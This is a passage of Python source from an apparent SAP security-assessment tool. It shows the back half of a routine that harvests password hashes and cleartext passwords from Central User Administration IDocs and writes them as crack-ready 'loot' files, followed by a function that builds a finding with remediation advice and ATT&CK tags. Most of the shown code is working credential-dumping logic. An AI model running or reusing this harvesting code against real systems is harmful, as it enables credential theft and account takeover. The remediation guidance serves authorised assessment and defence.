        bits = []
        if h.get("bcode"):
            bits.append(f"bcode={h['bcode']}")
        if h.get("passcode"):
            bits.append(f"passcode={h['passcode']}")
        if h.get("pwdsaltedhash"):
            bits.append(f"pwdsaltedhash={h['pwdsaltedhash']}")
        if bits:
            history_lines.append(
                f"{uname} docnum={rec.get('docnum','')} "
                + " ".join(bits))

    # ---- write loot ----
    loot_dir = _ensure_cua_loot_dir()
    ts = _ts_utc()
    sid = (node.sid or "UNK").upper()
    paths: list = []

    bcode_lines, passcode_lines, saph_lines, cleartext_lines = [], [], [], []
    sidecar: list = []

    for uname, rec in current_by_user.items():
        h = rec.get("hashes") or {}
        if h.get("bcode"):
            bcode_lines.append(_sapb_record(uname, h["bcode"]))
            result["bcode_count"] += 1
        if h.get("passcode"):
            passcode_lines.append(_sapg_record(uname, h["passcode"]))
            result["passcode_count"] += 1
        if h.get("pwdsaltedhash"):
            saph_lines.append(_saph_record(uname, h["pwdsaltedhash"]))
            result["pwdsaltedhash_count"] += 1
        if rec.get("cleartext"):
            cleartext_lines.append(f"{uname}:{rec['cleartext']}")
            result["cleartext_count"] += 1

        sidecar.append({
            "username":      uname,
            "codvn":          h.get("codvn", ""),
            "bcode":          h.get("bcode", "") or None,
            "passcode":       h.get("passcode", "") or None,
            "pwdsaltedhash":  h.get("pwdsaltedhash", "") or None,
            "cleartext":      rec.get("cleartext", "") or None,
            "src_sid":        sid,
            "src_role":       role,
            "idoc_num":       rec.get("docnum", ""),
            "extracted_at":   datetime.now(timezone.utc).isoformat(
                timespec="seconds"),
            "source":         ("EDI_SEGMENTS_GET_ALL" if use_bapi
                                else f"RFC_READ_TABLE/{data_table_used}"),
        })

    def _pw(suffix, lines):
        if not lines:
            return
        p = os.path.join(loot_dir,
                          f"{sid}_cua_{suffix}_{ts}.jtr"
                          if suffix != "cleartext"
                          else f"{sid}_cua_cleartext_{ts}.txt")
        _write_jtr_file(p, lines)
        paths.append(p)

    _pw("bcode", bcode_lines)
    _pw("passcode", passcode_lines)
    _pw("pwdsaltedhash", saph_lines)
    _pw("cleartext", cleartext_lines)

    if history_lines:
        hp = os.path.join(loot_dir,
                           f"{sid}_cua_history_{ts}.txt")
        _write_jtr_file(hp, sorted(history_lines))
        paths.append(hp)

    if sidecar:
        jp = os.path.join(loot_dir, f"{sid}_cua_hashes_{ts}.json")
        _write_jsonl_sidecar(jp, sidecar)
        paths.append(jp)

    result["ok"] = True
    result["users_extracted"] = len(current_by_user)
    result["loot_paths"] = paths

    _log(f"[+] {node.sid}: harvested {len(current_by_user)} user(s) "
         f"(bcode={result['bcode_count']} "
         f"passcode={result['passcode_count']} "
         f"pwdsaltedhash={result['pwdsaltedhash_count']} "
         f"cleartext={result['cleartext_count']}); "
         f"{len(paths)} loot file(s) written")

    return result


def _ensure_cua_loot_dir() -> str:
    """Resolve the loot directory for CUA hashes.  Pulled out of
    :func:`harvest_cua_hashes` so tests can monkey-patch it with a
    temp path without touching ``sapmap_state``."""
    from sapmap_state import ensure_loot_dir
    return ensure_loot_dir("cua_hashes")


# ---------------------------------------------------------------------------
# Finding builder — called by the GUI route to surface a harvest
# result on the node.  Kept here (not in sapmap_findings) so the GUI
# shim is dumb.
# ---------------------------------------------------------------------------

def build_harvest_finding(result: dict, node: SAPNode) -> Optional[Finding]:
    """Return a Finding to attach to ``node`` based on a harvest
    result, or ``None`` when nothing material happened (e.g. a
    standalone system).

    Severity ladder:
      * CRITICAL — any password material extracted
      * HIGH     — cleartext password found in E1XPASSWORD
      * INFO     — CUA system with 0 harvestable IDocs
    """
    if not result.get("ok"):
        return None
    if result.get("cua_role") == "standalone":
        return None

    users = result.get("users_extracted", 0)
    cleartext = result.get("cleartext_count", 0)

    if cleartext:
        sev = Severity.HIGH
    elif users:
        sev = Severity.CRITICAL
    else:
        sev = Severity.INFO

    bits = []
    if result.get("bcode_count"):
        bits.append(f"{result['bcode_count']} BCODE")
    if result.get("passcode_count"):
        bits.append(f"{result['passcode_count']} PASSCODE")
    if result.get("pwdsaltedhash_count"):
        bits.append(f"{result['pwdsaltedhash_count']} PWDSALTEDHASH")
    if cleartext:
        bits.append(f"{cleartext} cleartext")
    harvest_desc = ", ".join(bits) if bits else "no new material"

    detail = (f"CUA role: {result.get('cua_role')}; "
              f"scanned {result.get('idocs_scanned')} USERCLONE IDoc(s); "
              f"extracted {users} user(s): {harvest_desc}.")

    return Finding(
        name="CUA IDoc hash harvest",
        severity=sev,
        description=("Password hashes replicated via Central User "
                     "Administration USERCLONE IDocs were extracted "
                     "via EDI_SEGMENTS_GET_ALL (SAPLEDI1) or "
                     "RFC_READ_TABLE on EDID4/EDIDD and written to "
                     "loot/cua_hashes/."),
        remediation=("Revoke S_RFC on function group EDI1 for every "
                      "RFC user that is not the CUA service account — "
                      "this covers EDI_SEGMENTS_GET_ALL, "
                      "EDI_DOCUMENT_OPEN_FOR_READ and "
                      "EDI_DOCUMENT_CLOSE_READ, which are the "
                      "RFC-remote primitives that return IDoc "
                      "segment data (IDOC_READ_COMPLETELY is "
                      "no longer RFC-remote).  Revoke S_TABU_NAM / "
                      "S_TABU_DIS on auth-group 'EC' for the same "
                      "users so direct RFC_READ_TABLE on EDIDC / "
                      "EDID4 / EDIDD is also denied.  Audit SAL for "
                      "EDI_SEGMENTS_GET_ALL and RFC_READ_TABLE calls "
                      "on EDIDC / EDID4 / EDIDD.  Consider SAP Note "
                      "2293011 / UCON for the WebSocket-RFC "
                      "scenario."),
        detail=detail,
        attack_techniques=["T1003", "T1552.001"],
    )
